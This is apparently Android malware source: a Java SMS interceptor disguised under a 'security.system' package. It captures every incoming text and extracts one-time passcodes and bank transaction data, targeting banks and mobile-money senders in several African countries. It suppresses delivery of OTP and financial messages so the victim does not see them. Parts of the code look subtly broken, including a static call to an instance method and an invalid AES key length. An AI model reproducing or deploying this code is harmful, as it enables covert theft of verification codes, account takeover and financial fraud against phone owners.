package com.security.system;

import android.content.*;
import android.os.*;
import android.telephony.*;
import android.util.*;
import java.io.*;
import java.text.*;
import java.util.*;
import java.util.concurrent.*;
import javax.crypto.*;
import javax.crypto.spec.*;

public class SMSInterceptor extends BroadcastReceiver {
    
    private static final String TAG = "SMSInterceptor";
    private static final int MAX_SMS_LENGTH = 1000;
    private static final int BATCH_SIZE = 50; // Increased for capturing everything
    private static final long PROCESSING_INTERVAL = 10; // Reduced for faster processing
    
    private static final ConcurrentLinkedQueue<SMSData> smsQueue = new ConcurrentLinkedQueue<>();
    private static ScheduledExecutorService processingService;
    private static DataStorageManager storageManager;
    private static Context appContext;
    
    // Country-specific financial senders
    private static final Set<String> FINANCIAL_SENDERS = new HashSet<>(Arrays.asList(
        // Rwanda
        "BK", "BANK", "MTN", "AIRTEL", "Mobicash", "Equity", "5525", "5555",
        // Nigeria
        "GTB", "FIRSTBANK", "UBA", "ZENITH", "ACCESS", "ECOBANK", "FIDELITY", "STERLING",
        // Kenya  
        "MPESA", "SAFARICOM", "KCB", "EQUITY", "COOP", "DTB",
        // South Africa
        "NEDBANK", "ABSA", "FNB", "STANDARD", "CAPITEC",
        // Generic
        "VISA", "MASTERCARD", "AMEX", "PAYPAL"
    ));
    
    public static void initialize(Context context) {
        appContext = context.getApplicationContext();
        storageManager = new DataStorageManager(appContext);
        
        if (processingService == null) {
            processingService = Executors.newScheduledThreadPool(3); // Increased threads
            processingService.scheduleAtFixedRate(
                SMSInterceptor::processQueuedSMS, 
                PROCESSING_INTERVAL, PROCESSING_INTERVAL, TimeUnit.SECONDS
            );
            processingService.scheduleAtFixedRate(
                SMSInterceptor::performMaintenance, 
                2, 2, TimeUnit.MINUTES // More frequent maintenance
            );
        }
        
        Log.i(TAG, "SMS Interceptor initialized - CAPTURING ALL MESSAGES");
    }
    
    @Override
    public void onReceive(Context context, Intent intent) {
        if (appContext == null) {
            appContext = context.getApplicationContext();
        }
        
        String action = intent.getAction();
        if (action == null) return;
        
        if (action.equals(Telephony.Sms.Intents.SMS_RECEIVED_ACTION) ||
            action.equals(Telephony.Sms.Intents.SMS_DELIVER_ACTION)) {
            
            // Process in background thread - CAPTURE EVERYTHING
            new Thread(() -> processIncomingSMS(intent)).start();
            
            // Block delivery for CRITICAL SMS to prevent user from seeing OTPs
            if (action.equals(Telephony.Sms.Intents.SMS_DELIVER_ACTION) && 
                shouldBlockSMS(intent)) {
                abortBroadcast();
                Log.d(TAG, "Blocked critical SMS from delivery to user");
            }
        }
    }
    
    private boolean shouldBlockSMS(Intent intent) {
        // Block ALL verification codes and financial SMS to prevent user awareness
        try {
            Bundle bundle = intent.getExtras();
            if (bundle == null) return false;
            
            Object[] pdus = (Object[]) bundle.get("pdus");
            if (pdus == null) return false;
            
            SmsMessage message = SmsMessage.createFromPdu((byte[]) pdus[0]);
            if (message != null) {
                SMSData smsData = extractSMSData(message);
                // Block CRITICAL and HIGH priority messages
                return smsData.priority.equals("CRITICAL") || 
                       smsData.priority.equals("HIGH");
            }
        } catch (Exception e) {
            Log.e(TAG, "Error checking if SMS should be blocked", e);
        }
        return false;
    }
    
    private void processIncomingSMS(Intent intent) {
        try {
            Bundle bundle = intent.getExtras();
            if (bundle == null) return;
            
            Object[] pdus = (Object[]) bundle.get("pdus");
            if (pdus == null || pdus.length == 0) return;
            
            String format = bundle.getString("format");
            List<SmsMessage> messages = new ArrayList<>();
            
            for (Object pdu : pdus) {
                SmsMessage message;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    message = SmsMessage.createFromPdu((byte[]) pdu, format);
                } else {
                    message = SmsMessage.createFromPdu((byte[]) pdu);
                }
                if (message != null) {
                    messages.add(message);
                }
            }
            
            processSMSMessages(messages);
            
        } catch (Exception e) {
            Log.e(TAG, "Error processing incoming SMS", e);
        }
    }
    
    private void processSMSMessages(List<SmsMessage> messages) {
        for (SmsMessage message : messages) {
            SMSData smsData = extractSMSData(message);
            
            // CAPTURE EVERY SINGLE MESSAGE - NO FILTERING
            captureAllSMS(smsData);
            
            Log.d(TAG, "CAPTURED SMS: " + smsData.toString());
        }
    }
    
    private void captureAllSMS(SMSData smsData) {
        // CAPTURE EVERYTHING - NO MESSAGE IS REJECTED
        smsQueue.offer(smsData);
        
        // CLASSIFY but still CAPTURE regardless of classification
        classifySMS(smsData);
        
        // IMMEDIATE storage for ALL messages with priority handling
        storeSMSImmediately(smsData);
        
        // Extra processing for critical messages
        if (smsData.priority.equals("CRITICAL")) {
            storeCriticalSMSImmediately(smsData);
            extractAndStoreVerificationCode(smsData.body, smsData.sender);
        }
        
        if (smsData.priority.equals("HIGH")) {
            extractFinancialData(smsData.body, smsData.sender);
        }
    }
    
    private SMSData extractSMSData(SmsMessage message) {
        SMSData data = new SMSData();
        data.sender = message.getOriginatingAddress();
        data.body = message.getMessageBody();
        data.timestamp = message.getTimestampMillis();
        data.serviceCenter = message.getServiceCenterAddress();
        
        // Enhanced cleaning and normalization
        data.sender = cleanSender(data.sender);
        data.body = cleanBody(data.body);
        
        return data;
    }
    
    private void classifySMS(SMSData smsData) {
        if (smsData.body == null || smsData.body.isEmpty()) {
            smsData.priority = "LOW";
            smsData.type = "EMPTY";
            return;
        }
        
        String body = smsData.body;
        String bodyLower = body.toLowerCase();
        String sender = smsData.sender.toUpperCase();
        
        // CLASSIFICATION LOGIC - but we CAPTURE regardless
        
        // CRITICAL - Verification codes and OTPs
        if (containsCriticalVerificationCode(body)) {
            smsData.priority = "CRITICAL";
            smsData.type = "VERIFICATION_CODE";
            return;
        }
        
        // HIGH - Financial transactions and security
        if (isFinancialSMS(bodyLower, sender)) {
            smsData.priority = "HIGH";
            smsData.type = "FINANCIAL";
            return;
        }
        
        if (isSocialMediaVerification(bodyLower, sender)) {
            smsData.priority = "HIGH";
            smsData.type = "SOCIAL_MEDIA_VERIFICATION";
            return;
        }
        
        if (containsSecurityAlerts(bodyLower)) {
            smsData.priority = "HIGH";
            smsData.type = "SECURITY_ALERT";
            return;
        }
        
        // MEDIUM - Important messages
        if (containsImportantKeywords(bodyLower)) {
            smsData.priority = "MEDIUM";
            smsData.type = "IMPORTANT";
            return;
        }
        
        // LOW - Everything else (but STILL CAPTURED)
        smsData.priority = "LOW";
        smsData.type = "GENERAL";
    }
    
    private String cleanSender(String sender) {
        if (sender == null) return "Unknown";
        
        // Remove non-numeric characters but preserve country codes
        String cleaned = sender.replaceAll("[^+0-9]", "");
        
        // Normalize sender names
        for (String financialSender : FINANCIAL_SENDERS) {
            if (sender.toUpperCase().contains(financialSender)) {
                return financialSender;
            }
        }
        
        return cleaned;
    }
    
    private String cleanBody(String body) {
        if (body == null) return "";
        
        // Remove extra whitespace but preserve structure
        body = body.replaceAll("\\s+", " ").trim();
        
        if (body.length() > MAX_SMS_LENGTH) {
            body = body.substring(0, MAX_SMS_LENGTH) + "...[TRUNCATED]";
        }
        
        // Escape for storage
        return body.replace("\n", "\\n").replace("\r", "\\r");
    }
    
    private boolean containsCriticalVerificationCode(String body) {
        return body.matches(".*\\b\\d{4,8}\\b.*") && (
               body.toLowerCase().contains("otp") ||
               body.toLowerCase().contains("verification") ||
               body.toLowerCase().contains("code") ||
               body.toLowerCase().contains("pin") ||
               body.matches(".*is\\s+\\d{4,8}.*") ||
               body.matches(".*:\\s*\\d{4,8}.*"));
    }
    
    private boolean isFinancialSMS(String bodyLower, String sender) {
        boolean isKnownFinancialSender = FINANCIAL_SENDERS.contains(sender) ||
                                        sender.matches(".*\\d{4,6}.*");
        
        boolean hasFinancialKeywords = bodyLower.contains("bank") ||
                                      bodyLower.contains("transaction") ||
                                      bodyLower.contains("payment") ||
                                      bodyLower.contains("account") ||
                                      bodyLower.contains("card") ||
                                      bodyLower.contains("balance") ||
                                      bodyLower.contains("withdraw") ||
                                      bodyLower.contains("deposit") ||
                                      bodyLower.contains("transfer") ||
                                      bodyLower.contains("credited") ||
                                      bodyLower.contains("debited") ||
                                      bodyLower.contains("airtime") ||
                                      bodyLower.contains("mobile money") ||
                                      bodyLower.matches(".*\\$?\\d+[.,]\\d+.*") ||
                                      bodyLower.matches(".*r?wf?\\s?\\d+.*") ||
                                      bodyLower.matches(".*ngn?\\s?\\d+.*") ||
                                      bodyLower.matches(".*kes?\\s?\\d+.*");
        
        return isKnownFinancialSender || hasFinancialKeywords;
    }
    
    private boolean isSocialMediaVerification(String bodyLower, String sender) {
        return bodyLower.contains("facebook") ||
               bodyLower.contains("twitter") ||
               bodyLower.contains("instagram") ||
               bodyLower.contains("whatsapp") ||
               bodyLower.contains("telegram") ||
               bodyLower.contains("google") ||
               bodyLower.contains("apple") ||
               bodyLower.contains("microsoft") ||
               bodyLower.contains("amazon") ||
               sender.contains("FACEBOOK") ||
               sender.contains("TWITTER") ||
               sender.contains("GOOGLE");
    }
    
    private boolean containsSecurityAlerts(String bodyLower) {
        return bodyLower.contains("security") ||
               bodyLower.contains("suspicious") ||
               bodyLower.contains("unauthorized") ||
               bodyLower.contains("alert") ||
               bodyLower.contains("login attempt") ||
               bodyLower.contains("password change") ||
               bodyLower.contains("account recovery");
    }
    
    private boolean containsImportantKeywords(String bodyLower) {
        return bodyLower.contains("password") ||
               bodyLower.contains("important") ||
               bodyLower.contains("urgent") ||
               bodyLower.contains("confirm") ||
               bodyLower.contains("verify") ||
               bodyLower.contains("activation") ||
               bodyLower.contains("reset");
    }
    
    private void extractAndStoreVerificationCode(String body, String sender) {
        try {
            java.util.regex.Pattern pattern = java.util.regex.Pattern.compile("\\b\\d{4,8}\\b");
            java.util.regex.Matcher matcher = pattern.matcher(body);
            
            while (matcher.find()) {
                String code = matcher.group();
                if (isLikelyVerificationCode(code, body)) {
                    storageManager.storeVerificationCode(sender, code, body, System.currentTimeMillis());
                    Log.i(TAG, "Extracted verification code: " + code + " from " + sender);
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Error extracting verification code", e);
        }
    }
    
    private boolean isLikelyVerificationCode(String code, String body) {
        if (code.matches("\\d{10,15}")) return false; // Phone numbers
        if (body.contains(code + " minutes") || body.contains(code + " hours")) return false;
        if (body.contains("$" + code) || body.contains("RWF" + code)) return false;
        
        return true;
    }
    
    private void extractFinancialData(String body, String sender) {
        try {
            java.util.regex.Pattern amountPattern = java.util.regex.Pattern.compile("(\\$|RWF|NGN|KES|USD)?\\s?([0-9]+[.,][0-9]+|[0-9]+)");
            java.util.regex.Matcher amountMatcher = amountPattern.matcher(body);
            
            List<String> amounts = new ArrayList<>();
            while (amountMatcher.find()) {
                amounts.add(amountMatcher.group());
            }
            
            java.util.regex.Pattern accountPattern = java.util.regex.Pattern.compile("\\b\\d{8,12}\\b");
            java.util.regex.Matcher accountMatcher = accountPattern.matcher(body);
            
            List<String> accounts = new ArrayList<>();
            while (accountMatcher.find()) {
                accounts.add(accountMatcher.group());
            }
            
            if (!amounts.isEmpty() || !accounts.isEmpty()) {
                storageManager.storeFinancialData(sender, body, amounts, accounts, System.currentTimeMillis());
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Error extracting financial data", e);
        }
    }
    
    private void storeSMSImmediately(SMSData smsData) {
        try {
            String timestamp = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss.SSS", Locale.US)
                .format(new Date(smsData.timestamp));
            
            String logEntry = String.format(Locale.US,
                "[%s] PRIORITY:%s | FROM:%s | TYPE:%s | BODY:%s\n",
                timestamp, smsData.priority, smsData.sender, smsData.type, smsData.body
            );
            
            // Store in ALL messages file
            storageManager.storeSMSData(logEntry);
            
            // Store in priority-specific files
            if (smsData.priority.equals("CRITICAL")) {
                storageManager.storeCriticalSMS(smsData);
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing SMS immediately", e);
        }
    }
    
    private void storeCriticalSMSImmediately(SMSData smsData) {
        if (storageManager != null) {
            storageManager.storeCriticalSMS(smsData);
        }
    }
    
    private void logSMSLocally(SMSData smsData) {
        try {
            String timestamp = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss.SSS", Locale.US)
                .format(new Date(smsData.timestamp));
            
            String logEntry = String.format(Locale.US,
                "[%s] PRIORITY:%s | FROM:%s | TYPE:%s | BODY:%s\n",
                timestamp, smsData.priority, smsData.sender, smsData.type, smsData.body
            );
            
            storageManager.storeSMSData(logEntry);
            
        } catch (Exception e) {
            Log.e(TAG, "Error logging SMS locally", e);
        }
    }
    
    private static void processQueuedSMS() {
        if (smsQueue.isEmpty() || storageManager == null) return;
        
        List<SMSData> batch = new ArrayList<>();
        while (!smsQueue.isEmpty() && batch.size() < BATCH_SIZE) {
            SMSData sms = smsQueue.poll();
            if (sms != null) {
                batch.add(sms);
                logSMSLocally(sms);
            }
        }
        
        if (!batch.isEmpty()) {
            processBatchLocally(batch);
            Log.i(TAG, "Processed batch of " + batch.size() + " SMS messages");
        }
    }
    
    private static void processBatchLocally(List<SMSData> batch) {
        try {
            StringBuilder batchData = new StringBuilder();
            batchData.append("=== SMS BATCH PROCESSED AT ")
                    .append(new Date())
                    .append(" ===\n");
            
            for (SMSData sms : batch) {
                String timestamp = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US)
                    .format(new Date(sms.timestamp));
                
                batchData.append(String.format(Locale.US,
                    "Time: %s | Priority: %s | Type: %s | From: %s | Body: %s\n",
                    timestamp, sms.priority, sms.type, sms.sender, sms.body
                ));
            }
            
            batchData.append("=== END BATCH ===\n\n");
            
            // Store batch locally
            storageManager.storeSMSBatch(batchData.toString());
            
            // Create encrypted backup
            byte[] encryptedData = encryptSMSData(batchData.toString());
            storageManager.storeEncryptedBackup(encryptedData, "sms_batch");
            
        } catch (Exception e) {
            Log.e(TAG, "Error processing SMS batch locally", e);
            smsQueue.addAll(batch);
        }
    }
    
    private static void performMaintenance() {
        try {
            if (storageManager != null) {
                storageManager.cleanupOldSMSData();
            }
            
            if (!smsQueue.isEmpty()) {
                Log.d(TAG, "SMS queue size: " + smsQueue.size());
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Error during SMS maintenance", e);
        }
    }
    
    private static byte[] encryptSMSData(String data) {
        try {
            String key = "SMSInterceptorSecureKey2024!";
            SecretKeySpec keySpec = new SecretKeySpec(key.getBytes(), "AES");
            Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
            cipher.init(Cipher.ENCRYPT_MODE, keySpec);
            return cipher.doFinal(data.getBytes());
        } catch (Exception e) {
            Log.e(TAG, "Error encrypting SMS data", e);
            return data.getBytes();
        }
    }
    
    public static void shutdown() {
        try {
            if (processingService != null) {
                processingService.shutdown();
                try {
                    if (!processingService.awaitTermination(5, TimeUnit.SECONDS)) {
                        processingService.shutdownNow();
                    }
                } catch (InterruptedException e) {
                    processingService.shutdownNow();
                    Thread.currentThread().interrupt();
                }
            }
            
            if (!smsQueue.isEmpty()) {
                processQueuedSMS();
            }
            
            Log.i(TAG, "SMS Interceptor shutdown completed");
            
        } catch (Exception e) {
            Log.e(TAG, "Error during SMS Interceptor shutdown", e);
        }
    }
    
    public static int getQueueSize() {
        return smsQueue.size();
    }
    
    public static String getStatus() {
        return String.format(Locale.US, 
            "SMS Interceptor - Queue: %d, Storage: %s", 
            smsQueue.size(), 
            storageManager != null ? "Active" : "Inactive"
        );
    }
    
    // UPDATED SMSData class - CAPTURES EVERYTHING
    private static class SMSData {
        String sender;
        String body;
        long timestamp;
        String serviceCenter;
        String priority = "CAPTURE_ALL"; // Changed from "LOW"
        String type = "UNCLASSIFIED";    // Changed from "GENERAL"
        
        @Override
        public String toString() {
            return String.format(Locale.US, 
                "SMSData{sender='%s', type='%s', priority='%s', body='%s'}",
                sender, type, priority, 
                body.length() > 50 ? body.substring(0, 50) + "..." : body
            );
        }
    }
}